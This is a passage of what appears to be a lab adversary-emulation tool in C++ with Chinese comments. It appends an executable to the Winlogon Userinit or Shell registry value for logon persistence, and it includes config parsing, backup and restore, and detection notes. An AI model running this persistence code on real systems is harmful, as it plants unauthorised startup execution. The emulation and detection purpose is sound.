// 本段函数：readUtf8File、parseJsonObject 与其内部词法辅助、loadConfig 的 JSON 层读取。
// 输入：≤1 MiB 的 UTF-8 JSON 对象文件；输出：字符串键值表与未知字段告警。
// 失败分支：语法/编码错误抛 E_JSON(3)；已知字段类型不符抛 E_VERIFY(3)。
// ConfigMap：扁平字符串键值表；重复键在解析期即拒绝，避免后者静默覆盖前者。
using ConfigMap = std::vector<std::pair<std::string, std::string>>;
// readUtf8File：读入配置文件并拒绝 BOM、NUL 字节、超 1 MiB 与目录路径。
std::string readUtf8File(const std::wstring& path, bool& exists) {
    exists = false;
    DWORD attrs = GetFileAttributesW(path.c_str());
    if (attrs == INVALID_FILE_ATTRIBUTES) return "";
    if (attrs & FILE_ATTRIBUTE_DIRECTORY) throw CardError(1, "E_ARG", "config path is a directory");
    exists = true;
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    // 权限不足单独归 E_PERM，其余打开失败归 E_ARG，与 D02 第 3.2 节一致。
    if (h == INVALID_HANDLE_VALUE) {
        if (GetLastError() == ERROR_ACCESS_DENIED)
            throw CardError(4, "E_PERM", "config read denied");
        throw CardError(1, "E_ARG", "config file not readable");
    }
    DWORD size = GetFileSize(h, nullptr);
    if (size == INVALID_FILE_SIZE || size > kMaxCfgBytes) { CloseHandle(h); throw CardError(3, "E_JSON", "config size invalid"); }
    std::string text(size, '\0');
    DWORD got = 0;
    BOOL ok = size == 0 || ReadFile(h, &text[0], size, &got, nullptr);
    CloseHandle(h);
    if (!ok || got != size) throw CardError(3, "E_JSON", "config read failed");
    // UTF-8 BOM 与内嵌 NUL 均按 D02 拒绝，避免解析器把 BOM 当作键名首字符。
    if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
        static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF)
        throw CardError(3, "E_JSON", "UTF-8 BOM not allowed");
    if (text.find('\0') != std::string::npos) throw CardError(3, "E_JSON", "NUL byte in config");
    return text;
}
// parseHex4 / appendUtf8CodePoint：把 JSON \uXXXX 转义（含代理对）转换为 UTF-8 字节。
bool parseHex4(const std::string& s, size_t pos, unsigned int& cp) {
    if (pos + 4 > s.size()) return false;
    cp = 0;
    for (size_t i = 0; i < 4; ++i) {
        unsigned char c = static_cast<unsigned char>(s[pos + i]);
        cp <<= 4;
        if (c >= '0' && c <= '9') cp |= c - '0';
        else if (c >= 'a' && c <= 'f') cp |= c - 'a' + 10;
        else if (c >= 'A' && c <= 'F') cp |= c - 'A' + 10;
        else return false;
    }
    return true;
}
void appendUtf8CodePoint(std::string& out, unsigned int cp) {
    // 按 RFC 8259 转义值生成合法 UTF-8；代理对在上层合并后再编码。
    if (cp <= 0x7F) out.push_back(static_cast<char>(cp));
    else if (cp <= 0x7FF) {
        out.push_back(static_cast<char>(0xC0 | (cp >> 6)));
        out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
    } else if (cp <= 0xFFFF) {
        out.push_back(static_cast<char>(0xE0 | (cp >> 12)));
        out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
        out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
    } else {
        out.push_back(static_cast<char>(0xF0 | (cp >> 18)));
        out.push_back(static_cast<char>(0x80 | ((cp >> 12) & 0x3F)));
        out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
        out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
    }
}
// parseJsonString：从 pos（指向引号）解析字符串字面量，递增 pos 到闭引号之后。
bool parseJsonString(const std::string& s, size_t& pos, std::string& out) {
    out.clear();
    if (pos >= s.size() || s[pos] != '"') return false;
    ++pos;
    while (pos < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[pos]);
        // 未转义控制字符在 JSON 中非法；闭引号结束当前字符串。
        if (c < 0x20) return false;
        if (c == '"') { ++pos; return true; }
        if (c != '\\') { out.push_back(static_cast<char>(c)); ++pos; continue; }
        if (++pos >= s.size()) return false;
        char esc = s[pos++];
        switch (esc) {
            case '"': out.push_back('"'); break;
            case '\\': out.push_back('\\'); break;
            case '/': out.push_back('/'); break;
            case 'b': out.push_back('\b'); break;
            case 'f': out.push_back('\f'); break;
            case 'n': out.push_back('\n'); break;
            case 'r': out.push_back('\r'); break;
            case 't': out.push_back('\t'); break;
            case 'u': {
                unsigned int cp = 0;
                if (!parseHex4(s, pos, cp)) return false;
                pos += 4;
                // 高代理需紧跟低代理；否则视为非法转义序列。
                if (cp >= 0xD800 && cp <= 0xDBFF) {
                    if (pos + 6 > s.size() || s[pos] != '\\' || s[pos + 1] != 'u') return false;
                    unsigned int lo = 0;
                    if (!parseHex4(s, pos + 2, lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                    pos += 6;
                    cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;
                appendUtf8CodePoint(out, cp);
                break;
            }
            default: return false;
        }
    }
    return false;
}
// skipJsonValue：跳过非字符串值（数字、布尔、null、对象、数组），记录其首字符供类型判定。
bool skipJsonValue(const std::string& s, size_t& pos, char& first) {
    while (pos < s.size() && std::isspace(static_cast<unsigned char>(s[pos]))) ++pos;
    if (pos >= s.size()) return false;
    first = s[pos];
    if (first == '"') { std::string tmp; return parseJsonString(s, pos, tmp); }
    if (first == '{' || first == '[') {
        char close = first == '{' ? '}' : ']';
        int depth = 0;
        ++pos;
        while (pos < s.size()) {
            char c = s[pos++];
            if (c == '"') { std::string tmp; size_t back = pos - 1; if (!parseJsonString(s, back, tmp)) return false; pos = back; }
            else if (c == first) ++depth;
            else if (c == close) { if (--depth == 0) return true; }
        }
        return false;
    }
    size_t start = pos;
    while (pos < s.size() && !std::isspace(static_cast<unsigned char>(s[pos])) &&
           s[pos] != ',' && s[pos] != '}' && s[pos] != ']') ++pos;
    std::string token = s.substr(start, pos - start);
    return !token.empty() && token.find_first_not_of("0123456789.eE+-truefalsnul") == std::string::npos;
}
// parseJsonObject：严格解析扁平 JSON 对象；返回所有字符串字段与非字符串字段首字符。
bool parseJsonObject(const std::string& s, ConfigMap& out, std::vector<std::pair<std::string, char>>& nonStrings) {
    size_t pos = 0;
    auto skipWs = [&]() { while (pos < s.size() && (s[pos] == ' ' || s[pos] == '\t' || s[pos] == '\r' || s[pos] == '\n')) ++pos; };
    skipWs();
    if (pos >= s.size() || s[pos] != '{') return false;  // 顶层必须为对象（RFC 8259）。
    ++pos; skipWs();
    if (pos < s.size() && s[pos] == '}') { ++pos; skipWs(); return pos == s.size(); }
    while (pos < s.size()) {
        std::string key, val;
        if (!parseJsonString(s, pos, key)) return false;
        // 键名限定小写字母、数字与下划线，防止异常键名进入配置层。
        for (char c : key) if (!std::isalnum(static_cast<unsigned char>(c)) && c != '_') return false;
        skipWs();
        if (pos >= s.size() || s[pos] != ':') return false;
        ++pos; skipWs();
        if (pos < s.size() && s[pos] == '"') {
            if (!parseJsonString(s, pos, val)) return false;
            auto it = std::find_if(out.begin(), out.end(), [&](const auto& kv) { return kv.first == key; });
            if (it != out.end()) return false;  // 重复键拒绝，避免静默覆盖。
            out.emplace_back(key, val);
        } else {
            char first = 0;
            if (!skipJsonValue(s, pos, first)) return false;
            nonStrings.emplace_back(key, first);
        }
        skipWs();
        if (pos >= s.size()) return false;
        if (s[pos] == ',') { ++pos; skipWs(); continue; }
        if (s[pos] == '}') { ++pos; break; }
        return false;
    }
    skipWs();
    return pos == s.size();  // 拒绝闭括号之后的尾随内容。
}
```
条件：见卡头前提；本段另需配置文件为 UTF-8 无 BOM、顶层 JSON 对象且 ≤1 MiB；`skipJsonValue` 仅识别 RFC 8259 允许的常见字面量，非法 token 按 `E_JSON` 拒绝。
检测/噪声：无独立行为，随主流程（配置加载）触发；解析失败仅在 `stderr` 记 `fatal`，不打印文件原文，也不产生注册表事件。

### 4. 四层配置合并、命令行解析与选项校验

本段按 D02 第 2、3 节实现四层合并：编译期默认宏 → JSON 字段 → `CSKF_*` 环境变量 → 命令行参数；随后解析模式与目标选项，并校验路径长度、宿主存在性、扩展名、Windows 目录排除以及备份文件后缀。任何权限或格式不符都在访问注册表之前退出。

```cpp
// Winlogon启动项修改.cpp 第 4/11 段：四层配置合并、命令行解析与选项校验
// 本段函数：getEnvWide、loadConfig、parseCli、validateOptions。
// 输入：argc/wmain 宽参数、CSKF_* 环境变量与 JSON 配置；输出：合并后的 Options。
// 失败分支：参数/必填/格式错误 E_ARG(1)，JSON 错误 E_JSON(3)，字段类型不符 E_VERIFY(3)，读取被拒 E_PERM(4)。
// getEnvWide：读取当前进程环境变量；未设置或空串均视为未设置（D02 合并规则）。
bool getEnvWide(const char* name, std::wstring& out) {
    DWORD n = GetEnvironmentVariableA(name, nullptr, 0);
    if (n <= 1) return false;  // 0 表示不存在，1 表示只有结尾 NUL（空串）。
    std::string raw(n, '\0');
    DWORD got = GetEnvironmentVariableA(name, &raw[0], n);
    if (got == 0 || got >= n) return false;
    raw.resize(got);
    out = wideFromUtf8(raw);  // 环境值非合法 UTF-8 时按 E_VERIFY 拒绝。
    return true;
}
// envOrMacro：先读 CSKF_<NAME>，未设置时使用编译期默认宏（仅供隔离靶场）。
std::wstring envOrMacro(const char* envName, const std::wstring& macroDefault) {
    std::wstring v;
    return getEnvWide(envName, v) ? v : macroDefault;
}
// loadConfig：命令行 > 环境变量 > JSON 字段 > 编译期默认宏；只读取本卡字段。
void loadConfig(Options& o, const CliOverride& cli) {
    // 编译期默认宏层：可由 cl /D 覆盖，但仍只能是本机隔离靶场默认值。
#ifndef CSKF_HOST_EXE_DEFAULT
#define CSKF_HOST_EXE_DEFAULT L"C:\\lab\\persist\\demo-host.exe"
#endif
#ifndef CSKF_BACKUP_REG_DEFAULT
#define CSKF_BACKUP_REG_DEFAULT L"./backup/winlogon.reg"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT L"INFO"
#endif
    o.hostExe = CSKF_HOST_EXE_DEFAULT;
    o.backupReg = CSKF_BACKUP_REG_DEFAULT;
    o.logLevel = CSKF_LOG_LEVEL_DEFAULT;
    // JSON 层：显式配置路径不存在按 E_ARG；默认路径不存在时跳过，不报错。
    bool cfgExists = false;
    if (o.configExplicit) {
        if (!regularFileExists(o.configFile)) throw CardError(1, "E_ARG", "explicit config file not found");
    }
    std::string text = o.configExplicit ? readUtf8File(o.configFile, cfgExists)
                                        : readUtf8File(L"./cskf.json", cfgExists);
    if (cfgExists) {
        ConfigMap kv;
        std::vector<std::pair<std::string, char>> nonStrings;
        if (!parseJsonObject(text, kv, nonStrings))
            throw CardError(3, "E_JSON", "config JSON syntax invalid");
        const std::string known[] = {"host_exe", "backup_reg", "log_level"};
        // 已知字段类型不符归 E_VERIFY；未知字段仅记 WARN 键名，不打印字段值。
        for (const auto& bad : nonStrings) {
            if (std::find(std::begin(known), std::end(known), bad.first) != std::end(known))
                throw CardError(3, "E_VERIFY", "known config field is not a string");
            emitLog(kLevelWarn, "config.unknown_field", 0, "unknown config field ignored: " + bad.first);
        }
        for (const auto& pair : kv) {
            if (pair.first == "host_exe") o.hostExe = wideFromUtf8(pair.second);
            else if (pair.first == "backup_reg") o.backupReg = wideFromUtf8(pair.second);
            else if (pair.first == "log_level") o.logLevel = wideFromUtf8(pair.second);
            else emitLog(kLevelWarn, "config.unknown_field", 0, "unknown config field ignored: " + pair.first);
        }
    } else {
        emitLog(kLevelWarn, "config.default_missing", 0, "default config ./cskf.json absent; defaults used");
    }
    // 环境变量层：仅覆盖未由命令行显式提供的字段，空串视为未设置。
    std::wstring envVal;
    if (!cli.hostExe && getEnvWide("CSKF_HOST_EXE", envVal)) o.hostExe = envVal;
    if (!cli.backupReg && getEnvWide("CSKF_BACKUP_REG", envVal)) o.backupReg = envVal;
    if (!cli.logLevel && getEnvWide("CSKF_LOG_LEVEL", envVal)) o.logLevel = envVal;
    // 命令行层：优先级最高；由 parseCli 记录的出现标记决定覆盖。
    if (cli.hostExe) o.hostExe = cli.hostExeVal;
    if (cli.backupReg) o.backupReg = cli.backupRegVal;
    if (cli.logLevel) o.logLevel = cli.logLevelVal;
    // 把日志阈值同步到全局，使 config.loaded 之后的日志按最终级别过滤。
    std::string lvl = utf8FromWide(o.logLevel);
    g_logLevel = lvl == "DEBUG" ? kLevelDebug : lvl == "WARN" ? kLevelWarn :
                 lvl == "ERROR" ? kLevelError : kLevelInfo;
    emitLog(kLevelInfo, "config.loaded", 0,
            "config loaded: host=" + utf8FromWide(o.hostExe) +
            " backup=" + utf8FromWide(o.backupReg) +
            " log_level=" + lvl + " json_loaded=" + (cfgExists ? "true" : "false"));
}
// parseCli：解析宽字符命令行；未知参数、缺值与模式冲突均抛 E_ARG(1)。
void parseCli(int argc, wchar_t** argv, Options& o, CliOverride& cli) {
    bool modeSeen = false;
    for (int i = 1; i < argc; ++i) {
        std::wstring arg = argv[i];
        auto needValue = [&](const wchar_t* flag) -> std::wstring {
            // 参数值必须独立成项且其后仍有元素；空值按缺值拒绝。
            if (i + 1 >= argc || argv[i + 1][0] == L'\0')
                throw CardError(1, "E_ARG", "missing value for " + utf8FromWide(flag));
            return argv[++i];
        };
        if (arg == L"--help") { o.help = true; return; }  // 帮助分支跳过配置加载与注册表访问。
        else if (arg == L"--config") { o.configFile = needValue(L"--config"); o.configExplicit = true; }
        else if (arg == L"--host-exe") { cli.hostExeVal = needValue(L"--host-exe"); cli.hostExe = true; }
        else if (arg == L"--backup-reg") { cli.backupRegVal = needValue(L"--backup-reg"); cli.backupReg = true; }
        else if (arg == L"--log-level") { cli.logLevelVal = needValue(L"--log-level"); cli.logLevel = true; }
        else if (arg == L"--target") {
            std::wstring t = needValue(L"--target");
            if (t == L"userinit") o.target = TargetValue::Userinit;
            else if (t == L"shell") o.target = TargetValue::Shell;
            else throw CardError(1, "E_ARG", "--target must be userinit or shell");
        }
        else if (arg == L"--selftest") { if (modeSeen) throw CardError(1, "E_ARG", "conflicting mode flags"); o.mode = Mode::Selftest; modeSeen = true; }
        else if (arg == L"--apply") { if (modeSeen) throw CardError(1, "E_ARG", "conflicting mode flags"); o.mode = Mode::Apply; modeSeen = true; }
        else if (arg == L"--restore") { if (modeSeen) throw CardError(1, "E_ARG", "conflicting mode flags"); o.mode = Mode::Restore; modeSeen = true; }
        else throw CardError(1, "E_ARG", "unknown option: " + utf8FromWide(arg));
    }
}
// validateOptions：校验日志级别、路径长度与宿主/备份路径约束，均发生在注册表访问前。
void validateOptions(const Options& o) {
    std::string lvl = utf8FromWide(o.logLevel);
    // 日志级别枚举必须在 D02 允许集合内，避免大小写或拼写错误被静默当 INFO。
    if (lvl != "DEBUG" && lvl != "INFO" && lvl != "WARN" && lvl != "ERROR")
        throw CardError(1, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR");
    if (o.hostExe.empty() || o.hostExe.size() > kMaxPath ||
        o.backupReg.empty() || o.backupReg.size() > kMaxPath)
        throw CardError(1, "E_ARG", "path empty or longer than 260 characters");
    if (o.configExplicit && (o.configFile.empty() || o.configFile.size() > kMaxPath))
        throw CardError(1, "E_ARG", "config path invalid");
    // 宿主须为 .exe 且能归整为绝对路径；裸文件名会由系统按搜索路径解析，故拒绝。
    if (!endsWithWide(o.hostExe, L".exe"))
        throw CardError(1, "E_ARG", "host_exe must end with .exe");
    std::wstring hostFull;
    if (!fullPathWide(o.hostExe, hostFull) || hostFull.find_first_of(L"\\/") == std::wstring::npos)
        throw CardError(1, "E_ARG", "host_exe must be an absolute path");
    // 拒绝 Windows 系统目录内的宿主，避免把系统程序误当自备测试宿主。
    wchar_t sysDir[MAX_PATH] = {};
    GetSystemDirectoryW(sysDir, MAX_PATH);
    if (lowerWide(hostFull).find(lowerWide(std::wstring(sysDir) + L"\\")) == 0)
        throw CardError(1, "E_ARG", "host_exe must not reside in Windows system directory");
    if (!regularFileExists(hostFull))
        throw CardError(1, "E_ARG", "host_exe file not found");
    std::wstring backupFull;
    // 备份路径须可归整为绝对路径且以 .reg 结尾，确保 reg export/import 目标明确。
    if (!fullPathWide(o.backupReg, backupFull) || !endsWithWide(backupFull, L".reg"))
        throw CardError(1, "E_ARG", "backup_reg must be a .reg absolute path");
}
```
条件：见卡头前提；本段另需 `<HOST_EXE>` 已存在于本地且为自备 `.exe`；`--help` 分支跳过配置加载与注册表访问。
检测/噪声：无独立行为，随主流程（配置合并与自检/应用/恢复）触发；`config.loaded` 与 `config.unknown_field` 仅写 `stderr` JSON Lines，不写真实凭据与配置原文。

### 5. Winlogon 值格式与路径安全校验

本段负责把读到的原完整值与 `<HOST_EXE>` 安全地拼成逗号分隔列表，并在拼接前检查非法字符、路径空格引号与列表长度。所有拒绝都发生在写注册表之前；拼接结果保留原值文本，不做替换式覆盖。

```cpp
// Winlogon启动项修改.cpp 第 5/11 段：Winlogon 值格式与路径安全校验
// 本段函数：valueNameFor、defaultValueFor、isSafeCommandText、quoteIfSpaces、
//           splitCommaList、buildAppendedValue、isDefaultBaseline。
// 输入：当前 REG_SZ 原值与归整后的宿主绝对路径；输出：追加后的新值或拒绝原因。
// 失败分支：非法命令字符、未闭合引号或超长值抛 E_ARG(1)，原值非默认基线由上层判 E_VERIFY(3)。
// valueNameFor / defaultValueFor：把目标枚举映射到值名与系统默认基线字符串。
const wchar_t* valueNameFor(TargetValue t) {
    return t == TargetValue::Userinit ? kValueUserinit : kValueShell;
}
const wchar_t* defaultValueFor(TargetValue t) {
    return t == TargetValue::Userinit ? kDefaultUserinit : kDefaultShell;
}
// isSafeCommandText：拒绝可能改变命令解析或注入额外动作的元字符与控制字符。
bool isSafeCommandText(const std::wstring& s) {
    int quoteDepth = 0;
    for (wchar_t c : s) {
        // Winlogon 按逗号拆列表后交给 CreateProcess；这些元字符不应出现在白名单路径中。
        if (c < 0x20 || c == L'&' || c == L'|' || c == L'<' || c == L'>' ||
            c == L'^' || c == L'%' || c == L';' || c == L'`' || c == L'\'')
            return false;
        if (c == L'"') { if (++quoteDepth > 2) return false; }
    }
    return quoteDepth == 0;  // 引号必须成对闭合，避免残留未闭合引号截断路径。
}
// quoteIfSpaces：路径含空格时用双引号包住，避免 Winlogon 拆分后只取到前半段。
std::wstring quoteIfSpaces(const std::wstring& path) {
    if (path.find(L' ') == std::wstring::npos) return path;
    return L"\"" + path + L"\"";
}
// splitCommaList：按逗号拆分 Winlogon 值，引号内的逗号不拆分，并去掉首尾空白。
std::vector<std::wstring> splitCommaList(const std::wstring& v) {
    std::vector<std::wstring> parts;
    std::wstring cur;
    bool inQuotes = false;
    for (wchar_t c : v) {
        if (c == L'"') { inQuotes = !inQuotes; cur.push_back(c); }
        else if (c == L',' && !inQuotes) {
            if (!cur.empty()) parts.push_back(cur);
            cur.clear();
        } else cur.push_back(c);
    }
    if (!cur.empty()) parts.push_back(cur);
    return parts;
}
// isDefaultBaseline：当前值等于默认基线时允许追加（忽略 ASCII 大小写差异）。
bool isDefaultBaseline(TargetValue t, const std::wstring& current) {
    return lowerWide(current) == lowerWide(defaultValueFor(t));
}
// buildAppendedValue：保留原完整值并逗号分隔追加宿主；返回 REG_SZ 新值。
std::wstring buildAppendedValue(const std::wstring& current, const std::wstring& hostFull) {
    // 先校验现有值与宿主路径均不含危险字符，防止把既有异常值进一步放大。
    if (!isSafeCommandText(current) || !isSafeCommandText(hostFull))
        throw CardError(1, "E_ARG", "Winlogon value or host path contains unsafe characters");
    std::vector<std::wstring> tokens = splitCommaList(current);
    if (tokens.empty()) throw CardError(3, "E_VERIFY", "current Winlogon value has no token");
    // 若末尾逗号已存在（如默认 Userinit），不再插入第二个逗号，避免出现空项。
    bool trailingComma = !current.empty() && current.back() == L',';
    std::wstring appended = current + (trailingComma ? L"" : L",") + quoteIfSpaces(hostFull);
    if (appended.size() > kMaxValueChars)
        throw CardError(1, "E_ARG", "appended Winlogon value exceeds 1024 characters");
    std::vector<std::wstring> after = splitCommaList(appended);
    // 追加后必须恰好比原列表多一个可执行项，保证没有破坏既有启动项。
    if (after.size() != tokens.size() + 1)
        throw CardError(3, "E_VERIFY", "appended value token count unexpected");
    return appended;
}
```
条件：见卡头前提；本段另需当前值经 `isDefaultBaseline` 判定为系统默认基线；`quoteIfSpaces` 只处理空格，路径含其他非法元字符时直接拒绝。
检测/噪声：无独立行为，随 `--apply` 写值流程触发；值格式校验只在 `stderr` 记 `fatal`，不产生系统遥测；真实检测以 Sysmon 13 的 `Details` 字段为准。

### 6. 注册表只读查询与状态判定

本段用 `RegOpenKeyExW`/`RegQueryValueExW` 只读打开 `HKLM\...\Winlogon`，取得 `Userinit` 与 `Shell` 的 `REG_SZ` 值，并把权限拒绝与一般系统错误分别归类为 `E_PERM`(4) 与 `E_INTERNAL`(2)。`--selftest` 与 `--apply`/`--restore` 共用此状态读取路径。

```cpp
// Winlogon启动项修改.cpp 第 6/11 段：注册表只读查询与状态判定
// 本段函数：openWinlogon、readRegSz、readWinlogonState、checkWriteAdmin。
// 输入：访问权限掩码与值名；输出：句柄或 Userinit/Shell 当前字符串。
// 失败分支：访问被拒 E_PERM(4)，其他 API 失败 E_INTERNAL(2)，值类型非 REG_SZ E_VERIFY(3)。
// openWinlogon：按指定权限打开 HKLM 下的 Winlogon 键，调用方负责 RegCloseKey。
HKEY openWinlogon(REGSAM access) {
    HKEY h = nullptr;
    LONG rc = RegOpenKeyExW(HKEY_LOCAL_MACHINE, kWinlogonKey, 0, access, &h);
    if (rc == ERROR_ACCESS_DENIED)
        throw CardError(4, "E_PERM", "Winlogon key access denied (administrator required)");
    if (rc != ERROR_SUCCESS)
        throw CardError(2, "E_INTERNAL", "RegOpenKeyExW failed: " + std::to_string(rc));
    return h;
}
// readRegSz：读取单个 REG_SZ/REG_EXPAND_SZ 值并去掉末尾 NUL，拒绝其他值类型。
std::wstring readRegSz(HKEY h, const wchar_t* name) {
    DWORD type = 0, bytes = 0;
    LONG rc = RegQueryValueExW(h, name, nullptr, &type, nullptr, &bytes);
    if (rc == ERROR_FILE_NOT_FOUND) return L"";  // 值缺失返回空串，由调用方按基线判定。
    if (rc != ERROR_SUCCESS)
        throw CardError(2, "E_INTERNAL", "RegQueryValueExW size failed: " + std::to_string(rc));
    if (type != REG_SZ && type != REG_EXPAND_SZ)
        throw CardError(3, "E_VERIFY", "Winlogon value is not REG_SZ");
    if (bytes == 0) return L"";
    // 按字节数分配缓冲区并按 wchar_t 个数构造字符串，兼容末尾无 NUL 的异常值。
    std::vector<wchar_t> buf(bytes / sizeof(wchar_t) + 2, L'\0');
    rc = RegQueryValueExW(h, name, nullptr, &type,
                          reinterpret_cast<LPBYTE>(buf.data()), &bytes);
    if (rc != ERROR_SUCCESS)
        throw CardError(2, "E_INTERNAL", "RegQueryValueExW data failed: " + std::to_string(rc));
    size_t chars = bytes / sizeof(wchar_t);
    while (chars > 0 && buf[chars - 1] == L'\0') --chars;
    return std::wstring(buf.data(), chars);
}
// readWinlogonState：只读取出 Userinit 与 Shell，并记录状态事件（不含值原文）。
void readWinlogonState(std::wstring& userinit, std::wstring& shell) {
    HKEY h = openWinlogon(KEY_READ);
    // 单次打开句柄读完两个值，减少注册表访问次数与事件噪声。
    userinit = readRegSz(h, kValueUserinit);
    shell = readRegSz(h, kValueShell);
    RegCloseKey(h);
    bool uOk = isDefaultBaseline(TargetValue::Userinit, userinit);
    bool sOk = isDefaultBaseline(TargetValue::Shell, shell);
    // 日志只记是否处于默认基线，不 dump 整键内容，避免带出其他配置值。
    emitLog(kLevelInfo, "registry.state", 0,
            std::string("Winlogon state read: userinit_default=") + (uOk ? "1" : "0") +
            " shell_default=" + (sOk ? "1" : "0"));
}
// checkWriteAdmin：写注册表前检查提升令牌，并记 admin.check 事件。
void checkWriteAdmin() {
    emitLog(kLevelInfo, "admin.check", 0, "checking elevated administrator token");
    if (!isElevated())
        throw CardError(4, "E_PERM", "elevated administrator token required for HKLM write");
}
```
条件：见卡头前提；`--selftest` 只需 `KEY_READ`，`--apply`/`--restore` 另需提升后的管理员令牌；若当前值不是默认基线，`--apply` 将拒绝覆盖。
检测/噪声：只读 `RegQueryValueExW` 一般不产生 Sysmon 注册表写入事件；若系统开启注册表 SACL 审计，可见 4656/4663 读访问；`registry.state` 与 `admin.check` 仅为工具自产日志。

### 7. `reg.exe` 子进程执行封装

本段把备份导出、导入与默认值复位统一封装为对系统 `%SystemRoot%\System32\reg.exe` 的直接调用：通过 `CreateProcessW` + `CREATE_NO_WINDOW` 启动，不经过 shell、不从 `PATH` 搜索，参数整体加引号，等待上限 15 秒，超时先终止子进程再返回 `E_TIMEOUT`。调用方按动作名记录 `reg.exec` 事件。

```cpp
// Winlogon启动项修改.cpp 第 7/11 段：reg.exe 子进程执行封装
// 本段函数：runRegExe、regExport、regImport、regAddDefault。
// 输入：已加引号的参数向量与动作名；输出：reg.exe 退出码 0 或受控异常。
// 失败分支：启动失败 E_INTERNAL(2)，等待超时 E_TIMEOUT(2)，非零退出码 E_INTERNAL(2)。
// runRegExe：以绝对路径启动系统 reg.exe 并等待完成；args 由调用方完成引号包裹。
int runRegExe(const std::vector<std::wstring>& args, const char* action) {
    std::wstring exe = getSystemRegExe();
    std::wstring cmd = L"\"" + exe + L"\"";
    // 逐项拼接待执行命令行；不经过 cmd.exe，避免二次展开与路径劫持。
    for (const auto& a : args) cmd += L" " + a;
    std::vector<wchar_t> mutableCmd(cmd.begin(), cmd.end());
    mutableCmd.push_back(L'\0');  // CreateProcessW 要求可写命令行缓冲区。
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi{};
    BOOL ok = CreateProcessW(exe.c_str(), mutableCmd.data(), nullptr, nullptr, FALSE,
                             CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
    if (!ok) {
        if (GetLastError() == ERROR_ACCESS_DENIED)
            throw CardError(4, "E_PERM", "reg.exe launch denied");
        throw CardError(2, "E_INTERNAL", "reg.exe launch failed");
    }
    DWORD wait = WaitForSingleObject(pi.hProcess, kRegWaitMs);
    if (wait == WAIT_TIMEOUT) {
        // 超时先终止子进程再回收句柄，防止残留 reg.exe 持有备份文件。
        TerminateProcess(pi.hProcess, 1);
        WaitForSingleObject(pi.hProcess, 5000);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        throw CardError(2, "E_TIMEOUT", "reg.exe timed out");
    }
    if (wait != WAIT_OBJECT_0) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        throw CardError(2, "E_INTERNAL", "reg.exe wait failed");
    }
    DWORD code = 0;
    GetExitCodeProcess(pi.hProcess, &code);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    // 日志只记动作名与退出码，不打印完整的 reg 命令行或值内容。
    emitLog(kLevelInfo, "reg.exec", 0,
            std::string(action) + " completed: exit_code=" + std::to_string(code));
    if (code != 0)
        throw CardError(2, "E_INTERNAL", std::string(action) + " failed: " + std::to_string(code));
    return 0;
}
// regExport：导出整个 Winlogon 键到 <BACKUP_REG>，/y 允许在非交互环境覆盖（调用方已先拒绝已存在文件）。
void regExport(const std::wstring& backupFull) {
    emitLog(kLevelInfo, "backup.begin", 0, "reg export Winlogon key started");
    runRegExe({L"export", L"\"" + std::wstring(kWinlogonFull) + L"\"",
               L"\"" + backupFull + L"\"", L"/y"}, "reg export");
}
// regImport：导入整键备份，恢复导出时的 Userinit/Shell 等值。
void regImport(const std::wstring& backupFull) {
    runRegExe({L"import", L"\"" + backupFull + L"\""}, "reg import");
}
// regAddDefault：无备份时用 /f 复位单个值为系统默认基线。
void regAddDefault(TargetValue t) {
    std::wstring val = L"\"" + std::wstring(defaultValueFor(t)) + L"\"";
    runRegExe({L"add", L"\"" + std::wstring(kWinlogonFull) + L"\"",
               L"/v", valueNameFor(t), L"/t", L"REG_SZ", L"/d", val, L"/f"}, "reg add default");
}
```
条件：见卡头前提；本段另需 `%SystemRoot%\System32\reg.exe` 存在且当前进程可创建子进程；`--apply`/`--restore` 还需提升的管理员令牌。
检测/噪声：每次 `reg.exe` 调用会产生 Sysmon 1（`Image` 为系统 `reg.exe`，`ParentImage` 为本工具，`CommandLine` 含 `export`/`import`/`add` 与 `Winlogon` 路径）及安全日志 4688；`reg.exec` 为本工具自产日志，不等同于系统遥测。

### 8. 备份导出、导入与恢复校验

本段检查 `<BACKUP_REG>` 的 UTF-16LE BOM 与非空内容，避免把截断的 `.reg` 当成有效备份；`--apply` 在导出前拒绝覆盖已有备份。恢复阶段优先 `reg import <BACKUP_REG>`，备份缺失时走 `reg add` 复位 `Userinit` 与 `Shell` 两个默认值，最后统一回读复验基线。

```cpp
// Winlogon启动项修改.cpp 第 8/11 段：备份导出、导入与恢复校验
// 本段函数：verifyBackupFile、createBackup、importBackup、resetDefaultsViaReg、verifyRestoredState。
// 输入：归整后的 <BACKUP_REG> 绝对路径；输出：合法备份字节数或复位后的基线状态。
// 失败分支：备份已存在或被截断 E_VERIFY(3)，目录创建/导入失败 E_INTERNAL(2)，复验不符 E_VERIFY(3)。
// verifyBackupFile：核对 reg export 输出存在、非空且带 UTF-16LE BOM（0xFF 0xFE）。
long long verifyBackupFile(const std::wstring& backupFull) {
    if (!regularFileExists(backupFull))
        throw CardError(3, "E_VERIFY", "backup file missing after reg export");
    HANDLE h = CreateFileW(backupFull.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE)
        throw CardError(2, "E_INTERNAL", "backup file not readable");
    DWORD size = GetFileSize(h, nullptr);
